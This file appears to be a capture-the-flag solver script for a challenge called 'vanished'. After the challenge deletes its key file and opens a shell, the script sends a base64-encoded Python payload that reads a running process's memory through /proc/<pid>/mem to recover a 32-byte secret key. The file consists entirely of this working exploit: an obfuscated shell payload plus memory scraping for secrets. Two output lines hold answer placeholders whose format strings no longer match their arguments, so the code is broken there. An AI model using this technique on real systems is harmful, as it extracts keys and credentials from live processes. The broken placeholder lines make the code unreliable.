import base64
import re
import sys

# Runs on the remote box after `rm *` has deleted ./private_key.
# The chal.py process still holds the 32-byte key as a bytes object in its heap.
# We scan /proc/<pid>/mem of chal.py for PyBytesObject(len=32) and print candidates.
SCAN = r'''
import os,struct
for p in os.listdir('/proc'):
    if not p.isdigit():
        continue
    try:
        c=open('/proc/%s/cmdline'%p,'rb').read()
    except Exception:
        continue
    if b'chal.py' not in c:
        continue
    try:
        maps=open('/proc/%s/maps'%p).read().split('\n')
        m=open('/proc/%s/mem'%p,'rb',0)
    except Exception as e:
        print('ERR',p,e)
        continue
    for l in maps:
        f=l.split()
        if len(f)<2 or 'r' not in f[1]:
            continue
        a,b=[int(x,16) for x in f[0].split('-')]
        if b-a>(1<<28):
            continue
        try:
            m.seek(a); d=m.read(b-a)
        except Exception:
            continue
        i=d.find(struct.pack('<q',32))
        while i>=0:
            if i>=16 and i+48<len(d) and d[i+48]==0:
                rc=struct.unpack('<q',d[i-16:i-8])[0]
                data=d[i+16:i+48]
                if 0<rc<(1<<30) and len(set(data))>8:
                    print('CAND',p,rc,d[i-8:i].hex(),data.hex())
            i=d.find(struct.pack('<q',32),i+1)
'''


def main():
    rd = sys.stdin.buffer
    wr = sys.stdout.buffer
    buf = bytearray()

    def fill():
        chunk = rd.read1(65536)
        if not chunk:
            raise SystemExit('server closed')
        buf.extend(chunk)

    def until(pat):
        while True:
            m = re.search(pat, bytes(buf))
            if m:
                out = bytes(buf[:m.end()])
                del buf[:m.end()]
                return out
            fill()

    until(rb'\(y/N\): ')
    wr.write(b'y\n')
    wr.flush()
    until(rb'omg![^\n]*\n')  # rm * has run; the server now execs sh
    code = base64.b64encode(SCAN.encode()).decode()
    payload = 'echo M$((40+2)); echo %s | base64 -d | python3; echo N$((40+2))\n' % code
    wr.write(payload.encode())
    wr.flush()
    out = until(rb'N42\r?\n').decode(errors='replace')
    body = out.split('M42', 1)[-1]
    cands = []
    for line in body.splitlines():
        line = line.strip()
        if line.startswith('CAND '):
            parts = line.split()
            # CAND pid refcnt typehex datahex
            cands.append((int(parts[2]), parts[4]))
    if not cands:
        sys.stderr.write('no candidates\n' + body[-2000:] + '\n')
        return
    for rc, hx in cands:
        sys.stderr.write('CANDIDATE rc=%d ⟦answer:alpacahack-b-side/files/vanished/solver.py#1⟧\n' % (rc, hx))
    # random 32-byte key: no zero byte (~88% of the time), many distinct values; pointers/text fail this
    rnd = [c for c in cands if 0 not in bytes.fromhex(c[1]) and len(set(bytes.fromhex(c[1]))) >= 16]
    pick = next((c for c in rnd if c[0] == 1), next(iter(rnd), cands[0]))
    sys.stderr.write('RESULT:⟦answer:alpacahack-b-side/files/vanished/solver.py#1⟧\n' % pick[1])


if __name__ == '__main__':
    main()
